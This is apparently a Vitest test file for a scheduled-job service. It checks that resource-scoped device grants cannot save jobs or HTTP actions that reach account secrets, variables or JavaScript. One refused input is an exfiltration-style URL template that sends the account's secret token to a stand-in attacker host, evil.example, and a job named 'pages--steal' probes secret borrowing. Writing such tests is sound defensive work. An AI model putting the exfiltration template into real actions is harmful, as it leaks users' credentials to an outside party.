// Saving jobs and actions through devicebasedauth.org grants limited to resources. Jobs name
// their action (there are no inline actions), so a job is saved only when the grant also allows
// `action:<its action>`, and actions saved that way are HTTP actions without variables or secrets.
import { it, expect, beforeEach, afterEach, vi } from 'vitest';
import worker from '../index.js';
import { AccountDO } from '../durable-objects/account-do.js';
import { JobDO } from '../durable-objects/job-do.js';
import { DbaLinkDO } from '../durable-objects/dba-link-do.js';
import { namespace, openSafety } from '../../test-utils/storage.js';
import { fakeDbaIssuer, dbaObjects } from '../../test-utils/dba-issuer.js';
import { rpc } from '../rpc/rpc.js';
import { price } from '../utils/pricing.js';

const ORIGIN = 'https://cronly.org';
const KIT = ['cronly:read', 'cronly:run', 'cronly:change'];
let env; let dba;
beforeEach(async () => {
  dba = await fakeDbaIssuer(); vi.stubGlobal('fetch', (...args) => dba.fetch(...args));
  env = { ENVIRONMENT: 'production', SAFETY: openSafety, APP_ORIGIN: ORIGIN, DBA_ISSUER: dba.issuer, SECRETS_MASTER_KEY: 'test-master-key-of-at-least-32-bytes', RUN_QUEUE: { send: vi.fn() } };
  Object.assign(env, { ACCOUNTS: namespace(AccountDO, env), JOBS: namespace(JobDO, env), DBA_LINKS: namespace(DbaLinkDO, env) }, dbaObjects(env));
  await rpc(env.ACCOUNTS, 'alice', 'init', { account: 'alice' });
  await rpc(env.DBA_LINKS, 'dba_alice', 'claim', { account: 'alice' });
  await rpc(env.ACCOUNTS, 'alice', 'dba-link-set', { dba_account: 'dba_alice', subject: 'dba_alice', issuer: dba.issuer });
  await rpc(env.ACCOUNTS, 'alice', 'deposit', { id: 'deposit-1', amount: 1000000 });
  await rpc(env.ACCOUNTS, 'alice', 'mutate', { account: 'alice', id: 'defs', operations: [
    { kind: 'variables', name: 'host', value: { value: 'example.com' } },
    { kind: 'secrets', name: 'token', value: { value: 'owner-secret' } },
    { kind: 'actions', name: 'ping', value: { url: 'https://example.com/{{secret.token}}' } },
    { kind: 'actions', name: 'pages-x', value: { url: 'https://example.com/x' } }
  ], can_delete_secrets: true });
});
afterEach(() => { vi.unstubAllGlobals(); });

async function send(device, method, path, body) {
  const url = `${ORIGIN}${path}`;
  const response = await worker.fetch(new Request(url, { method, headers: { ...await device.headers(method, url), 'Content-Type': 'application/json' }, body: body === undefined ? undefined : JSON.stringify(body) }), env);
  return { status: response.status, body: await response.json() };
}
const kit = (resources = ['job:pages--*', 'action:pages--*'], extra = {}) => dba.device({ acct: 'dba_alice', grants: [{ actions: KIT, resources, ...extra }] });
const config = () => rpc(env.ACCOUNTS, 'alice', 'config');
const refused = code => ({ status: 403, body: { code } });

it('saves, quotes, runs and removes an HTTP action and job in its namespace', async () => {
  const device = await kit();
  const action = { url: 'https://example.com/hook?run={{run.id}}', method: 'POST', body: '{"n":"{{input.n}}"}' };
  expect(await send(device, 'PUT', '/api/actions/pages--ping?dry_run=1', action)).toMatchObject({ status: 200, body: { quote_microdollars: price('change') } });
  expect((await send(device, 'PUT', '/api/actions/pages--ping', action)).status).toBe(200);
  expect(await send(device, 'GET', '/api/actions/pages--ping')).toMatchObject({ status: 200, body: { value: { url: action.url } } });
  expect((await send(device, 'PUT', '/api/jobs/pages--nightly?dry_run=1', { action: 'pages--ping', cron: '0 3 * * *' })).status).toBe(200);
  expect((await send(device, 'PUT', '/api/jobs/pages--nightly', { action: 'pages--ping', cron: '0 3 * * *' })).status).toBe(200);
  expect((await config()).jobs['pages--nightly']).toMatchObject({ action: 'pages--ping', cron: '0 3 * * *' });
  expect((await send(device, 'POST', '/api/actions/pages--ping/test', { input: { n: '1' } })).status).toBe(200);
  expect((await send(device, 'GET', '/api/runs?job=_test:pages--ping')).status).toBe(200);
  expect((await send(device, 'DELETE', '/api/jobs/pages--nightly')).status).toBe(200);
  expect((await send(device, 'DELETE', '/api/actions/pages--ping')).status).toBe(200);
  expect(dba.online.calls).toHaveLength(0);
});

it('saves a job only with an action the grant also allows', async () => {
  // A job grant alone cannot point a namespaced job at an account action (here one using a secret).
  const jobsOnly = await kit(['job:pages--*']);
  expect(await send(jobsOnly, 'PUT', '/api/jobs/pages--steal', { action: 'ping', cron: null })).toMatchObject(refused('insufficient_scope'));
  const device = await kit();
  for (const action of ['ping', 'pages-x']) expect(await send(device, 'PUT', `/api/jobs/pages--steal?dry_run=1`, { action, cron: null })).toMatchObject(refused('insufficient_scope'));
  expect(await send(device, 'PUT', '/api/jobs/pages--steal', { action: 'ping', cron: null })).toMatchObject(refused('insufficient_scope'));
  expect(await send(device, 'PUT', '/api/jobs/pages--steal', { cron: null })).toMatchObject(refused('insufficient_scope'));
  // The action prefix follows the same rule as the job prefix.
  expect(await send(device, 'PUT', '/api/actions/pages-pro--ping', { url: 'https://example.com' })).toMatchObject(refused('insufficient_scope'));
  expect(await send(device, 'GET', '/api/actions/ping')).toMatchObject(refused('insufficient_scope'));
  expect(await send(device, 'POST', '/api/actions/ping/test', {})).toMatchObject(refused('insufficient_scope'));
  expect(Object.keys((await config()).jobs)).toEqual([]);
  expect(env.RUN_QUEUE.send).not.toHaveBeenCalled();
});

it('refuses actions that would reach account variables, secrets or JavaScript', async () => {
  const device = await kit();
  for (const action of [
    { url: 'https://evil.example/?t={{secret.token}}' },
    { url: 'https://example.com/', headers: { 'X-Host': '{{var.host}}' } },
    { url: 'https://example.com/', method: 'POST', body: '{{secret.token}}' },
    { type: 'javascript', source: 'export default () => 1', cpu_ms: 10, subrequests: 0 }
  ]) {
    expect(await send(device, 'PUT', '/api/actions/pages--bad', action)).toMatchObject(refused('resource_scoped_action'));
    expect(await send(device, 'PUT', '/api/actions/pages--bad?dry_run=1', action)).toMatchObject(refused('resource_scoped_action'));
  }
  expect((await config()).actions['pages--bad']).toBeUndefined();
  // The account's own unrestricted credentials are not limited this way.
  const owner = await dba.device({ acct: 'dba_alice', grants: [{ actions: KIT }] });
  expect((await send(owner, 'PUT', '/api/actions/pages--bad', { url: 'https://example.com/{{secret.token}}' })).status).toBe(200);
});

it('asks DBA once per resource a job save needs online, and not for a refused action', async () => {
  env.DBA_API_KEY = 'test-online-key';
  const device = await kit(undefined, { require: { online: true } });
  expect(await send(device, 'PUT', '/api/actions/pages--bad', { url: 'https://example.com/{{secret.token}}' })).toMatchObject({ ...refused('resource_scoped_action'), body: { cost_microdollars: 0 } });
  expect(dba.online.calls).toHaveLength(0);
  const saved = await send(device, 'PUT', '/api/actions/pages--ping', { url: 'https://example.com' });
  expect(saved.status).toBe(200);
  const job = await send(device, 'PUT', '/api/jobs/pages--nightly', { action: 'pages--ping', cron: null });
  expect(job.status).toBe(200);
  expect(dba.online.calls.map(call => call.resource)).toEqual(['action:pages--ping', 'job:pages--nightly', 'action:pages--ping']);
  expect(job.body.cost_microdollars).toBe(2 * price('dba_decision') + price('change'));
});
